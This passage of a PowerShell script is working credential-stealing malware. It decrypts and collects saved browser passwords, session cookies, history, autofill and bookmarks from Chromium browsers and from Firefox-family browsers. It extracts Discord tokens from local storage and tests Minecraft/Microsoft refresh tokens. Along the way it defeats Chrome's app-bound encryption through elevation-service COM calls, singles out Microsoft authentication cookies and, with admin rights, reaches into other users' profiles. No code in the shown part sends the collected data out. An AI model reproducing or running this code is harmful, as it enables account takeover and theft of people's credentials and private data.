        $Target.Access.Add($Process.Access)
    }
}
catch {
    Add-Err ("Merge: " + $_.Exception.Message)
}

if ($ValidateMinecraft) {
    $Checked = 0

    foreach ($Account in $script:McAccounts) {
        if ($Checked -ge $MaxMinecraftChecks) {
            break
        }

        if ($Account.Refresh.Count -eq 0) {
            continue
        }

        $Checked++
        $Outcome = Invoke-MinecraftAuth $Account.Refresh[0]

        if (
            $Outcome.Refresh -and
            -not $Account.Refresh.Contains($Outcome.Refresh)
        ) {
            $Account.Refresh.Insert(0, $Outcome.Refresh)
        }

        if ($Outcome.Ok) {
            $Account.Valid = $true
            $Account.LiveName = $Outcome.Name
            $Account.LiveUuid = $Outcome.Uuid

            if (
                $Outcome.Access -and
                -not $Account.Access.Contains($Outcome.Access)
            ) {
                $Account.Access.Insert(0, $Outcome.Access)
            }
        }
        else {
            $Account.Error = $Outcome.Error
        }

        Start-Sleep -Milliseconds 900
    }
}

# ============================================================================
# BROWSER / LEVELDB HELPERS
# ============================================================================

function Get-LevelDbBuffers {
    param([string]$Directory)

    $Buffers = New-Object System.Collections.Generic.List[byte[]]

    if (-not (Test-Path -LiteralPath $Directory)) {
        return ,$Buffers
    }

    $Files = @(
        Get-ChildItem `
            -LiteralPath $Directory `
            -File `
            -ErrorAction SilentlyContinue |
        Where-Object {
            $_.Extension -eq ".log" -or
            $_.Extension -eq ".ldb"
        } |
        Sort-Object `
            @{
                Expression = {
                    if ($_.Extension -eq ".log") {
                        0
                    }
                    else {
                        1
                    }
                }
            },
            LastWriteTime -Descending
    )

    foreach ($File in $Files) {
        try {
            $Bytes = Read-FileShared $File.FullName
        }
        catch {
            Add-Err (
                "LevelDB " +
                $File.Name +
                ": " +
                $_.Exception.Message
            )
            continue
        }

        if ($File.Extension -eq ".log") {
            $Buffers.Add($Bytes)
        }
        else {
            try {
                foreach (
                    $Block in [HmaLevelDb]::ReadBlocks($Bytes)
                ) {
                    $Buffers.Add($Block)
                }
            }
            catch {
                Add-Err (
                    "LevelDB blocks " +
                    $File.Name +
                    ": " +
                    $_.Exception.Message
                )
            }

            $Buffers.Add($Bytes)
        }
    }

    return ,$Buffers
}

function Test-TokenShape {
    param([string]$Token)

    if ($Token -like "mfa.*") {
        return $Token.Length -ge 60
    }

    $Parts = $Token.Split(".")

    if ($Parts.Count -ne 3) {
        return $false
    }

    if (
        $Parts[1].Length -lt 4 -or
        $Parts[1].Length -gt 9
    ) {
        return $false
    }

    if ($Parts[2].Length -lt 25) {
        return $false
    }

    $Raw = $Parts[0].Replace("-", "+").Replace("_", "/")

    while ($Raw.Length % 4 -ne 0) {
        $Raw += "="
    }

    try {
        $Decoded = [Text.Encoding]::ASCII.GetString(
            [Convert]::FromBase64String($Raw)
        )
    }
    catch {
        return $false
    }

    return $Decoded -match "^\d{16,21}$"
}

function Add-DiscordToken {
    param(
        [string]$Token,
        [string]$Source
    )

    if ([string]::IsNullOrWhiteSpace($Token)) {
        return
    }

    $Token = $Token.Trim().Trim(
        '"',
        "'",
        "`0",
        "`r",
        "`n"
    )

    if ($Token.Length -lt 30) {
        return
    }

    if (-not (Test-TokenShape $Token)) {
        $Fixed = $null

        for ($Cut = 1; $Cut -le 6; $Cut++) {
            if ($Token.Length -le $Cut) {
                break
            }

            $Candidate = $Token.Substring($Cut)

            if (Test-TokenShape $Candidate) {
                $Fixed = $Candidate
                break
            }
        }

        if (-not $Fixed) {
            return
        }

        $Token = $Fixed
    }

    if (-not $script:Discord.ContainsKey($Token)) {
        $script:Discord[$Token] = [PSCustomObject]@{
            Token = $Token
            Sources = New-Object System.Collections.Generic.List[string]
            Info = $null
            Extras = [ordered]@{}
            Error = ""
        }
    }

    if (
        -not $script:Discord[$Token].Sources.Contains($Source)
    ) {
        $script:Discord[$Token].Sources.Add($Source)
    }
}

function Read-DiscordLevelDb {
    param(
        [string]$Directory,
        [string]$Source,
        $Keys
    )

    foreach ($Buffer in (Get-LevelDbBuffers $Directory)) {
        $Text = (
            [Text.Encoding]::GetEncoding(28591).GetString(
                $Buffer
            )
        ) -replace "`0", ""

        foreach (
            $Match in [regex]::Matches(
                $Text,
                $script:TokenPattern
            )
        ) {
            Add-DiscordToken $Match.Value $Source
        }

        foreach (
            $Match in [regex]::Matches(
                $Text,
                "dQw4w9WgXcQ:([A-Za-z0-9+/=]{20,})"
            )
        ) {
            try {
                $Blob = [Convert]::FromBase64String(
                    $Match.Groups[1].Value
                )

                $Plain = Unprotect-ChromiumValue `
                    -Blob $Blob `
                    -MasterKey $Keys.Master `
                    -AppBoundKey $Keys.AppBound

                $Hit = [regex]::Match(
                    $Plain,
                    $script:TokenPattern
                )

                if ($Hit.Success) {
                    Add-DiscordToken $Hit.Value $Source
                }
            }
            catch {}
        }
    }
}

function Get-ElevatorCandidates {
    param(
        [string]$ExeName,
        [string]$InstallDirectory,
        [string]$Fallback
    )

    $Found = New-Object System.Collections.Generic.List[string]

    if (-not $InstallDirectory) {
        $InstallDirectory = Get-AppPathDirectory $ExeName
    }

    if ($InstallDirectory) {
        $Leaf = Split-Path -Leaf $InstallDirectory

        foreach (
            $Root in @(
                "HKLM:\SOFTWARE\Classes\CLSID",
                "HKLM:\SOFTWARE\WOW6432Node\Classes\CLSID"
            )
        ) {
            foreach (
                $Key in @(
                    Get-ChildItem `
                        -LiteralPath $Root `
                        -ErrorAction SilentlyContinue
                )
            ) {
                try {
                    $Server = (
                        Get-ItemProperty `
                            -LiteralPath (
                                Join-Path $Key.PSPath "LocalServer32"
                            ) `
                            -ErrorAction Stop
                    ).'(default)'

                    if (
                        $Server -and
                        $Server -like "*elevation_service.exe*" -and
                        (
                            $Server -like "*$InstallDirectory*" -or
                            $Server -like "*$Leaf*"
                        )
                    ) {
                        if (
                            -not $Found.Contains($Key.PSChildName)
                        ) {
                            $Found.Add($Key.PSChildName)
                        }
                    }
                }
                catch {}
            }
        }
    }

    if ($Fallback -and -not $Found.Contains($Fallback)) {
        $Found.Add($Fallback)
    }

    return ,$Found
}

function Get-ChromiumKeys {
    param(
        [string]$LocalState,
        [string]$ExeName,
        [string]$InstallDirectory,
        [string]$Fallback
    )

    $Result = @{
        Master = $null
        AppBound = $null
        Notes = New-Object System.Collections.Generic.List[string]
    }

    if (-not (Test-Path -LiteralPath $LocalState)) {
        return $Result
    }

    $State = $null

    try {
        $State = Get-Content `
            -LiteralPath $LocalState `
            -Raw `
            -ErrorAction Stop |
            ConvertFrom-Json -ErrorAction Stop
    }
    catch {
        $Result.Notes.Add("Local State unreadable")
        return $Result
    }

    if ($State.os_crypt.encrypted_key) {
        try {
            $Bytes = [Convert]::FromBase64String(
                $State.os_crypt.encrypted_key
            )

            if (
                $Bytes.Length -gt 5 -and
                [Text.Encoding]::ASCII.GetString(
                    $Bytes,
                    0,
                    5
                ) -eq "DPAPI"
            ) {
                $Trim = New-Object byte[] ($Bytes.Length - 5)
                [Array]::Copy($Bytes, 5, $Trim, 0, $Trim.Length)
                $Bytes = $Trim
            }

            $Result.Master = Unprotect-Dpapi $Bytes

            if (-not $Result.Master) {
                $Result.Notes.Add("master key DPAPI failed")
            }
        }
        catch {
            $Result.Notes.Add(
                "master key: " + $_.Exception.Message
            )
        }
    }

    if ($State.os_crypt.app_bound_encrypted_key) {
        try {
            $Bytes = Remove-AppbPrefix (
                [Convert]::FromBase64String(
                    $State.os_crypt.app_bound_encrypted_key
                )
            )

            $Plain = Remove-AppbPrefix (
                Unprotect-Dpapi $Bytes
            )

            if ($Plain -and $Plain.Length -eq 32) {
                $Result.AppBound = $Plain
            }
            elseif ($Plain) {
                $CacheKey = $ExeName + "|" + $InstallDirectory

                if (
                    -not $script:ElevatorCache.ContainsKey(
                        $CacheKey
                    )
                ) {
                    $script:ElevatorCache[$CacheKey] =
                        Get-ElevatorCandidates `
                            -ExeName $ExeName `
                            -InstallDirectory $InstallDirectory `
                            -Fallback $Fallback
                }

                foreach (
                    $Clsid in $script:ElevatorCache[$CacheKey]
                ) {
                    try {
                        $Key = Remove-AppbPrefix (
                            [HmaElevator]::DecryptKey(
                                $Clsid,
                                [byte[]]$Plain
                            )
                        )

                        if ($Key -and $Key.Length -eq 32) {
                            $Result.AppBound = $Key
                            break
                        }

                        $Result.Notes.Add(
                            $Clsid + ": short key"
                        )
                    }
                    catch {
                        $Result.Notes.Add(
                            $Clsid +
                            ": " +
                            $_.Exception.GetBaseException().Message
                        )
                    }
                }

                if (-not $Result.AppBound) {
                    $Result.Notes.Add(
                        "app-bound key refused by all elevation services"
                    )
                }
            }
        }
        catch {
            $Result.Notes.Add(
                "app-bound: " + $_.Exception.Message
            )
        }
    }

    if (
        $State.os_crypt.app_bound_encrypted_key -and
        -not $Result.AppBound
    ) {
        $Result.Notes.Add(
            "app-bound values will be skipped"
        )
    }

    return $Result
}

function Unprotect-ChromiumValue {
    param(
        [byte[]]$Blob,
        [byte[]]$MasterKey,
        [byte[]]$AppBoundKey,
        [switch]$CookieValue
    )

    if (-not $Blob -or $Blob.Length -eq 0) {
        return ""
    }

    try {
        $Prefix = ""

        if ($Blob.Length -ge 3) {
            $Prefix = [Text.Encoding]::ASCII.GetString(
                $Blob,
                0,
                3
            )
        }

        if (
            $Prefix -eq "v10" -or
            $Prefix -eq "v11" -or
            $Prefix -eq "v20"
        ) {
            $UseKey = $MasterKey

            if ($Prefix -eq "v20") {
                $UseKey = $AppBoundKey

                if (-not $UseKey) {
                    return "[v20 app-bound key unavailable]"
                }
            }

            if (-not $UseKey) {
                return "[no master key]"
            }

            if ($Blob.Length -lt 31) {
                return "[blob too short]"
            }

            $Nonce = New-Object byte[] 12
            [Array]::Copy($Blob, 3, $Nonce, 0, 12)

            $Cipher = New-Object byte[] ($Blob.Length - 31)
            [Array]::Copy(
                $Blob,
                15,
                $Cipher,
                0,
                $Cipher.Length
            )

            $Tag = New-Object byte[] 16
            [Array]::Copy(
                $Blob,
                $Blob.Length - 16,
                $Tag,
                0,
                16
            )

            $Plain = [HmaAesGcm]::Decrypt(
                $UseKey,
                $Nonce,
                $Cipher,
                $Tag
            )

            if (
                $CookieValue -and
                $Prefix -eq "v20" -and
                $Plain.Length -gt 32
            ) {
                $Trim = New-Object byte[] ($Plain.Length - 32)
                [Array]::Copy(
                    $Plain,
                    32,
                    $Trim,
                    0,
                    $Trim.Length
                )
                $Plain = $Trim
            }

            return [Text.Encoding]::UTF8.GetString(
                [byte[]]$Plain
            )
        }

        $Plain = Unprotect-Dpapi $Blob

        if ($Plain) {
            return [Text.Encoding]::UTF8.GetString($Plain)
        }

        return "[unsupported encryption]"
    }
    catch {
        return "[decrypt failed]"
    }
}

# ============================================================================
# COOKIE / HOST CLASSIFICATION
# ============================================================================

$script:MsaDomains = @(
    "microsoft.com",
    "microsoftonline.com",
    "live.com",
    "live.net",
    "microsoftonline.us",
    "msa.akadns.net",
    "xbox.com",
    "xboxlive.com",
    "minecraft.net",
    "office.com",
    "office365.com",
    "outlook.com",
    "sharepoint.com",
    "azure.com",
    "windows.com",
    "skype.com"
)

function Test-ImportantHost {
    param([string]$Name)

    if (-not $Name) {
        return $false
    }

    $Name = $Name.TrimStart(".").ToLowerInvariant()

    foreach (
        $Domain in $script:MsaDomains + @(
            "discord.com",
            "discordapp.com",
            "google.com",
            "youtube.com",
            "github.com",
            "roblox.com",
            "steampowered.com"
        )
    ) {
        if (
            $Name -eq $Domain -or
            $Name.EndsWith("." + $Domain)
        ) {
            return $true
        }
    }

    return $false
}

function Test-MsaHost {
    param([string]$Name)

    if (-not $Name) {
        return $false
    }

    $Name = $Name.TrimStart(".").ToLowerInvariant()

    foreach ($Domain in $script:MsaDomains) {
        if (
            $Name -eq $Domain -or
            $Name.EndsWith("." + $Domain)
        ) {
            return $true
        }
    }

    return $false
}

function Test-MsaCookie {
    param([string]$Name)

    if (-not $Name) {
        return $false
    }

    return $Name -match "(?i)^(ESTSAUTHPERSISTENT|ESTSAUTH|ESTSAUTHLIGHT|RPSSecAuth|MUID|ANON|AADSSO|SignInStateCookie|MSPAuth|MSPProf|MSPVis|NAP|WLSSC|PPAuth|JSH|MicrosoftApplicationsTelemetryDeviceId)$"
}

function Get-BrowserProfiles {
    param([string]$Root)

    $Profiles = New-Object System.Collections.Generic.List[string]

    if (
        (
            Test-Path -LiteralPath (
                Join-Path $Root "Login Data"
            )
        ) -or
        (
            Test-Path -LiteralPath (
                Join-Path $Root "Network\Cookies"
            )
        ) -or
        (
            Test-Path -LiteralPath (
                Join-Path $Root "Cookies"
            )
        )
    ) {
        $Profiles.Add($Root)
    }

    foreach (
        $Directory in @(
            Get-ChildItem `
                -LiteralPath $Root `
                -Directory `
                -ErrorAction SilentlyContinue
        )
    ) {
        if (
            $Directory.Name -notmatch
            "^(Default|Profile \d+|Guest Profile)$"
        ) {
            continue
        }

        if (
            (
                Test-Path -LiteralPath (
                    Join-Path $Directory.FullName "Login Data"
                )
            ) -or
            (
                Test-Path -LiteralPath (
                    Join-Path $Directory.FullName "Network\Cookies"
                )
            ) -or
            (
                Test-Path -LiteralPath (
                    Join-Path $Directory.FullName "Cookies"
                )
            )
        ) {
            $Profiles.Add($Directory.FullName)
        }
    }

    return $Profiles
}

function Read-Bookmarks {
    param(
        [string]$File,
        [string]$Browser,
        [string]$Profile
    )

    try {
        $Document = Get-Content `
            -LiteralPath $File `
            -Raw `
            -ErrorAction Stop |
            ConvertFrom-Json -ErrorAction Stop

        $Stack = New-Object System.Collections.Stack
        $Stack.Push($Document)

        while ($Stack.Count -gt 0) {
            $Node = $Stack.Pop()

            if ($null -eq $Node) {
                continue
            }

            if ($Node.type -eq "url" -and $Node.url) {
                $script:Bookmarks.Add(
                    [PSCustomObject]@{
                        Browser = $Browser
                        Profile = $Profile
                        Name = [string]$Node.name
                        Url = [string]$Node.url
                    }
                )
            }

            if ($Node.children) {
                foreach ($Child in @($Node.children)) {
                    $Stack.Push($Child)
                }
            }
        }
    }
    catch {
        Add-Err (
            "Bookmarks " +
            $Browser +
            ": " +
            $_.Exception.Message
        )
    }
}

# ============================================================================
# CHROMIUM COLLECTION
# ============================================================================

$Browsers = @(
    @{
        Name = "Chrome"
        Root = "$env:LOCALAPPDATA\Google\Chrome\User Data"
        Exe = "chrome.exe"
        Clsid = "708860E0-F641-4611-8895-7D867DD3675B"
    },
    @{
        Name = "Edge"
        Root = "$env:LOCALAPPDATA\Microsoft\Edge\User Data"
        Exe = "msedge.exe"
        Clsid = "1FCBE96C-1697-43AF-9140-2897C7C69767"
    },
    @{
        Name = "Brave"
        Root = "$env:LOCALAPPDATA\BraveSoftware\Brave-Browser\User Data"
        Exe = "brave.exe"
        Clsid = "576B31AF-6369-4B6B-8560-E5B203A97A8B"
    },
    @{
        Name = "Opera"
        Root = "$env:APPDATA\Opera Software\Opera Stable"
        Exe = "opera.exe"
        Clsid = ""
    },
    @{
        Name = "Opera GX"
        Root = "$env:APPDATA\Opera Software\Opera GX Stable"
        Exe = "opera.exe"
        Clsid = ""
    },
    @{
        Name = "Opera Beta"
        Root = "$env:APPDATA\Opera Software\Opera Next"
        Exe = "opera.exe"
        Clsid = ""
    },
    @{
        Name = "Vivaldi"
        Root = "$env:LOCALAPPDATA\Vivaldi\User Data"
        Exe = "vivaldi.exe"
        Clsid = ""
    },
    @{
        Name = "Chromium"
        Root = "$env:LOCALAPPDATA\Chromium\User Data"
        Exe = "chrome.exe"
        Clsid = ""
    },
    @{
        Name = "Yandex"
        Root = "$env:LOCALAPPDATA\Yandex\YandexBrowser\User Data"
        Exe = "browser.exe"
        Clsid = ""
    },
    @{
        Name = "CocCoc"
        Root = "$env:LOCALAPPDATA\CocCoc\Browser\User Data"
        Exe = "browser.exe"
        Clsid = ""
    },
    @{
        Name = "Naver Whale"
        Root = "$env:LOCALAPPDATA\Naver\Naver Whale\User Data"
        Exe = "whale.exe"
        Clsid = ""
    },
    @{
        Name = "Arc"
        Root = "$env:LOCALAPPDATA\Arc\User Data"
        Exe = "Arc.exe"
        Clsid = ""
    }
)

foreach ($Browser in $Browsers) {
    if (-not (Test-Path -LiteralPath $Browser.Root)) {
        continue
    }

    $Install = Get-AppPathDirectory $Browser.Exe

    $Keys = Get-ChromiumKeys `
        -LocalState (Join-Path $Browser.Root "Local State") `
        -ExeName $Browser.Exe `
        -InstallDirectory $Install `
        -Fallback $Browser.Clsid

    if ($Keys.Notes.Count -gt 0) {
        Add-Err (
            $Browser.Name +
            " keys: " +
            ($Keys.Notes -join " | ")
        )
    }

    foreach (
        $Profile in (Get-BrowserProfiles $Browser.Root)
    ) {
        $ProfileName = Split-Path $Profile -Leaf
        $Source = $Browser.Name + "/" + $ProfileName

        $LoginData = Join-Path $Profile "Login Data"

        if (
            $script:HasSql -and
            (Test-Path -LiteralPath $LoginData)
        ) {
            try {
                foreach (
                    $Row in @(
                        Invoke-SqlCopy `
                            $LoginData `
                            "SELECT origin_url,username_value,password_value,date_created FROM logins"
                    )
                ) {
                    $script:Passwords.Add(
                        [PSCustomObject]@{
                            Browser = $Browser.Name
                            Profile = $ProfileName
                            Url = [string]$Row[0]
                            Username = [string]$Row[1]
                            Password = Unprotect-ChromiumValue `
                                -Blob ([byte[]]$Row[2]) `
                                -MasterKey $Keys.Master `
                                -AppBoundKey $Keys.AppBound
                            Created = [string]$Row[3]
                        }
                    )
                }
            }
            catch {
                Add-Err (
                    "Passwords " +
                    $Source +
                    ": " +
                    $_.Exception.Message
                )
            }
        }

        $CookieDb = @(
            (Join-Path $Profile "Network\Cookies"),
            (Join-Path $Profile "Cookies")
        ) |
        Where-Object {
            Test-Path -LiteralPath $_
        } |
        Select-Object -First 1

        if ($script:HasSql -and $CookieDb) {
            try {
                foreach (
                    $Row in @(
                        Invoke-SqlCopy `
                            $CookieDb `
                            "SELECT host_key,name,path,encrypted_value,expires_utc,is_secure,is_httponly FROM cookies ORDER BY host_key LIMIT 6000"
                    )
                ) {
                    $HostName = [string]$Row[0]

                    $script:Cookies.Add(
                        [PSCustomObject]@{
                            Browser = $Browser.Name
                            Profile = $ProfileName
                            Host = $HostName
                            Name = [string]$Row[1]
                            Path = [string]$Row[2]
                            Value = Unprotect-ChromiumValue `
                                -Blob ([byte[]]$Row[3]) `
                                -MasterKey $Keys.Master `
                                -AppBoundKey $Keys.AppBound `
                                -CookieValue
                            Expires = [string]$Row[4]
                            Secure = [string]$Row[5]
                            HttpOnly = [string]$Row[6]
                            Important = Test-ImportantHost $HostName
                            Msa = Test-MsaHost $HostName
                            Critical = Test-MsaCookie (
                                [string]$Row[1]
                            )
                        }
                    )
                }
            }
            catch {
                Add-Err (
                    "Cookies " +
                    $Source +
                    ": " +
                    $_.Exception.Message
                )
            }
        }

        $HistoryDb = Join-Path $Profile "History"

        if (
            $script:HasSql -and
            (Test-Path -LiteralPath $HistoryDb)
        ) {
            try {
                foreach (
                    $Row in @(
                        Invoke-SqlCopy `
                            $HistoryDb `
                            "SELECT url,title,visit_count,last_visit_time FROM urls ORDER BY last_visit_time DESC LIMIT 1200"
                    )
                ) {
                    $script:History.Add(
                        [PSCustomObject]@{
                            Browser = $Browser.Name
                            Profile = $ProfileName
                            Url = [string]$Row[0]
                            Title = [string]$Row[1]
                            Visits = [string]$Row[2]
                            Last = [string]$Row[3]
                        }
                    )
                }
            }
            catch {
                Add-Err (
                    "History " +
                    $Source +
                    ": " +
                    $_.Exception.Message
                )
            }
        }

        $WebData = Join-Path $Profile "Web Data"

        if (
            $script:HasSql -and
            (Test-Path -LiteralPath $WebData)
        ) {
            try {
                foreach (
                    $Row in @(
                        Invoke-SqlCopy `
                            $WebData `
                            "SELECT name,value,count FROM autofill"
                    )
                ) {
                    $script:Autofill.Add(
                        [PSCustomObject]@{
                            Browser = $Browser.Name
                            Profile = $ProfileName
                            Field = [string]$Row[0]
                            Value = [string]$Row[1]
                            Count = [string]$Row[2]
                        }
                    )
                }
            }
            catch {
                Add-Err (
                    "Autofill " +
                    $Source +
                    ": " +
                    $_.Exception.Message
                )
            }
        }

        $BookmarkFile = Join-Path $Profile "Bookmarks"

        if (Test-Path -LiteralPath $BookmarkFile) {
            Read-Bookmarks `
                $BookmarkFile `
                $Browser.Name `
                $ProfileName
        }

        Read-DiscordLevelDb `
            -Directory (
                Join-Path $Profile "Local Storage\leveldb"
            ) `
            -Source $Source `
            -Keys $Keys
    }
}

# ============================================================================
# DISCORD DESKTOP
# ============================================================================

foreach ($Installation in @(
    @{
        Name = "Discord"
        Folder = "discord"
        Exe = "Discord.exe"
        Root = "$env:LOCALAPPDATA\Discord"
    },
    @{
        Name = "Discord Canary"
        Folder = "discordcanary"
        Exe = "DiscordCanary.exe"
        Root = "$env:LOCALAPPDATA\DiscordCanary"
    },
    @{
        Name = "Discord PTB"
        Folder = "discordptb"
        Exe = "DiscordPTB.exe"
        Root = "$env:LOCALAPPDATA\DiscordPTB"
    },
    @{
        Name = "Discord Development"
        Folder = "discorddevelopment"
        Exe = "DiscordDevelopment.exe"
        Root = "$env:LOCALAPPDATA\DiscordDevelopment"
    }
)) {
    $DataRoot = Join-Path $env:APPDATA $Installation.Folder

    if (-not (Test-Path -LiteralPath $DataRoot)) {
        continue
    }

    $InstallDir = Get-AppVersionDirectory `
        -Root $Installation.Root `
        -FolderPattern "app-*"

    $Keys = Get-ChromiumKeys `
        -LocalState (Join-Path $DataRoot "Local State") `
        -ExeName $Installation.Exe `
        -InstallDirectory $InstallDir `
        -Fallback ""

    if ($Keys.Notes.Count -gt 0) {
        Add-Err (
            $Installation.Name +
            " keys: " +
            ($Keys.Notes -join " | ")
        )
    }

    Read-DiscordLevelDb `
        -Directory (
            Join-Path $DataRoot "Local Storage\leveldb"
        ) `
        -Source $Installation.Name `
        -Keys $Keys
}

# ============================================================================
# GECKO
# ============================================================================

$GeckoProducts = @(
    @{
        Name = "Firefox"
        Profiles = "$env:APPDATA\Mozilla\Firefox\Profiles"
        Exe = "firefox.exe"
        Registry = @(
            "HKLM:\SOFTWARE\Mozilla\Mozilla Firefox"
        )
        Dirs = @(
            "$env:ProgramFiles\Mozilla Firefox",
            "${env:ProgramFiles(x86)}\Mozilla Firefox"
        )
    },
    @{
        Name = "LibreWolf"
        Profiles = "$env:APPDATA\LibreWolf\Profiles"
        Exe = "librewolf.exe"
        Registry = @()
        Dirs = @(
            "$env:ProgramFiles\LibreWolf"
        )
    },
    @{
        Name = "Waterfox"
        Profiles = "$env:APPDATA\Waterfox\Profiles"
        Exe = "waterfox.exe"
        Registry = @()
        Dirs = @(
            "$env:ProgramFiles\Waterfox"
        )
    }
)

function Find-GeckoInstall {
    param($Product)

    foreach ($Key in $Product.Registry) {
        try {
            $Version = (
                Get-ItemProperty `
                    -LiteralPath $Key `
                    -ErrorAction Stop
            ).CurrentVersion

            if ($Version) {
                $Directory = (
                    Get-ItemProperty `
                        -LiteralPath (
                            $Key +
                            "\" +
                            $Version +
                            "\Main"
                        ) `
                        -ErrorAction Stop
                ).'Install Directory'

                if (
                    $Directory -and
                    (
                        Test-Path -LiteralPath (
                            Join-Path $Directory "nss3.dll"
                        )
                    )
                ) {
                    return $Directory.TrimEnd("\")
                }
            }
        }
        catch {}
    }

    foreach ($Candidate in $Product.Dirs) {
        if (
            $Candidate -and
            (
                Test-Path -LiteralPath (
                    Join-Path $Candidate "nss3.dll"
                )
            )
        ) {
            return $Candidate
        }
    }

    $FromAppPath = Get-AppPathDirectory $Product.Exe

    if (
        $FromAppPath -and
        (
            Test-Path -LiteralPath (
                Join-Path $FromAppPath "nss3.dll"
            )
        )
    ) {
        return $FromAppPath
    }

    foreach (
        $Root in @(
            "$env:ProgramFiles\WindowsApps",
            "${env:ProgramFiles(x86)}\WindowsApps"
        )
    ) {
        if (-not (Test-Path -LiteralPath $Root)) {
            continue
        }

        try {
            foreach (
                $Package in @(
                    Get-ChildItem `
                        -LiteralPath $Root `
                        -Directory `
                        -Filter "Mozilla.Firefox_*" `
                        -ErrorAction SilentlyContinue
                )
            ) {
                foreach (
                    $Hit in @(
                        Get-ChildItem `
                            -LiteralPath $Package.FullName `
                            -Recurse `
                            -Depth 2 `
                            -Filter "nss3.dll" `
                            -File `
                            -ErrorAction SilentlyContinue
                    )
                ) {
                    return $Hit.DirectoryName
                }
            }
        }
        catch {}
    }

    return $null
}

function Read-GeckoProfile {
    param(
        [string]$ProfilePath,
        [string]$Label,
        [string]$InstallDirectory,
        [string]$Product
    )

    $ProfileName = Split-Path $ProfilePath -Leaf
    $Source = $Label + "/" + $ProfileName

    $Cookies = Join-Path $ProfilePath "cookies.sqlite"

    if (
        $script:HasSql -and
        (Test-Path -LiteralPath $Cookies)
    ) {
        try {
            foreach (
                $Row in @(
                    Invoke-SqlCopy `
                        $Cookies `
                        "SELECT host,name,path,value,expiry,isSecure,isHttpOnly FROM moz_cookies LIMIT 6000"
                )
            ) {
                $HostName = [string]$Row[0]

                $script:Cookies.Add(
                    [PSCustomObject]@{
                        Browser = $Product
                        Profile = $ProfileName
                        Host = $HostName
                        Name = [string]$Row[1]
                        Path = [string]$Row[2]
                        Value = [string]$Row[3]
                        Expires = [string]$Row[4]
                        Secure = [string]$Row[5]
                        HttpOnly = [string]$Row[6]
                        Important = Test-ImportantHost $HostName
                        Msa = Test-MsaHost $HostName
                        Critical = Test-MsaCookie (
                            [string]$Row[1]
                        )
                    }
                )
            }
        }
        catch {
            Add-Err (
                "Gecko cookies " +
                $Source +
                ": " +
                $_.Exception.Message
            )
        }
    }

    $Places = Join-Path $ProfilePath "places.sqlite"

    if (
        $script:HasSql -and
        (Test-Path -LiteralPath $Places)
    ) {
        try {
            foreach (
                $Row in @(
                    Invoke-SqlCopy `
                        $Places `
                        "SELECT url,title,visit_count,last_visit_date FROM moz_places ORDER BY last_visit_date DESC LIMIT 1200"
                )
            ) {
                $script:History.Add(
                    [PSCustomObject]@{
                        Browser = $Product
                        Profile = $ProfileName
                        Url = [string]$Row[0]
                        Title = [string]$Row[1]
                        Visits = [string]$Row[2]
                        Last = [string]$Row[3]
                    }
                )
            }

            foreach (
                $Row in @(
                    Invoke-SqlCopy `
                        $Places `
                        "SELECT b.title,p.url FROM moz_bookmarks b JOIN moz_places p ON b.fk=p.id WHERE b.type=1"
                )
            ) {
                $script:Bookmarks.Add(
                    [PSCustomObject]@{
                        Browser = $Product
                        Profile = $ProfileName
                        Name = [string]$Row[0]
                        Url = [string]$Row[1]
                    }
                )
            }
        }
        catch {
            Add-Err (
                "Gecko places " +
                $Source +
                ": " +
                $_.Exception.Message
            )
        }
    }

    $Logins = Join-Path $ProfilePath "logins.json"

    if (
        (Test-Path -LiteralPath $Logins) -and
        (
            Test-Path -LiteralPath (
                Join-Path $ProfilePath "key4.db"
            )
        )
    ) {
        if (-not $InstallDirectory) {
            Add-Err (
                "NSS " +
                $Source +
                ": no usable nss3.dll"
            )
            return
        }

        $Copy = Join-Path $HmaWork (
            [guid]::NewGuid().ToString("N")
        )

        New-Item `
            -ItemType Directory `
            -Path $Copy `
            -Force | Out-Null

        foreach (
            $Name in @(
                "key4.db",
                "cert9.db",
                "pkcs11.txt",
                "logins.json"
            )
        ) {
            $From = Join-Path $ProfilePath $Name

            if (Test-Path -LiteralPath $From) {
                try {
                    Copy-FileShared `
                        -Source $From `
                        -Destination (
                            Join-Path $Copy $Name
                        )
                }
                catch {}
            }
        }

        $Nss = $null

        try {
            $Nss = New-Object HmaNss `
                -ArgumentList @(
                    $InstallDirectory,
                    $Copy,
                    $FirefoxPrimaryPassword
                )

            $Document = Get-Content `
                -LiteralPath (
                    Join-Path $Copy "logins.json"
                ) `
                -Raw `
                -ErrorAction Stop |
                ConvertFrom-Json -ErrorAction Stop

            foreach ($Login in @($Document.logins)) {
                $User = ""
                $Pass = ""

                try {
                    $User = $Nss.Decrypt(
                        [string]$Login.encryptedUsername
                    )
                }
                catch {
                    $User = "[decrypt failed]"
                }

                try {
                    $Pass = $Nss.Decrypt(
                        [string]$Login.encryptedPassword
                    )
                }
                catch {
                    $Pass = "[decrypt failed]"
                }

                $script:Passwords.Add(
                    [PSCustomObject]@{
                        Browser = $Product
                        Profile = $ProfileName
                        Url = [string]$Login.hostname
                        Username = $User
                        Password = $Pass
                        Created = [string]$Login.timeCreated
                    }
                )
            }
        }
        catch {
            Add-Err (
                "NSS " +
                $Source +
                ": " +
                $_.Exception.GetBaseException().Message
            )
        }
        finally {
            if ($Nss) {
                try {
                    $Nss.Dispose()
                }
                catch {}
            }
        }
    }
}

foreach ($Product in $GeckoProducts) {
    if (-not (Test-Path -LiteralPath $Product.Profiles)) {
        continue
    }

    $Install = Find-GeckoInstall $Product

    if ($Install) {
        $Machine = Get-PeMachine (
            Join-Path $Install "nss3.dll"
        )

        if (
            $Machine -ne 0 -and
            (
                ($Machine -eq 0x8664) -ne
                $script:Is64
            )
        ) {
            Add-Err (
                $Product.Name +
                ": nss3.dll bitness mismatch"
            )
            $Install = $null
        }
    }

    foreach (
        $Profile in @(
            Get-ChildItem `
                -LiteralPath $Product.Profiles `
                -Directory `
                -ErrorAction SilentlyContinue
        )
    ) {
        Read-GeckoProfile `
            -ProfilePath $Profile.FullName `
            -Label $Product.Name `
            -InstallDirectory $Install `
            -Product $Product.Name
    }
}

if ($script:IsAdmin -and -not $script:IsSystem) {
    $OtherInstall = Find-GeckoInstall $GeckoProducts[0]

    foreach (
        $Directory in @(
            Get-ChildItem `
                -LiteralPath (
                    Join-Path $env:SystemDrive "Users"
                ) `
                -Directory `
                -ErrorAction SilentlyContinue
        )
    ) {
        if (
            $Directory.FullName -eq $env:USERPROFILE -or
            $Directory.Name -match
            "^(Public|Default|Default User|All Users|WDAGUtilityAccount)$"
        ) {
            continue
        }

        $Root = Join-Path `
            $Directory.FullName `
            "AppData\Roaming\Mozilla\Firefox\Profiles"

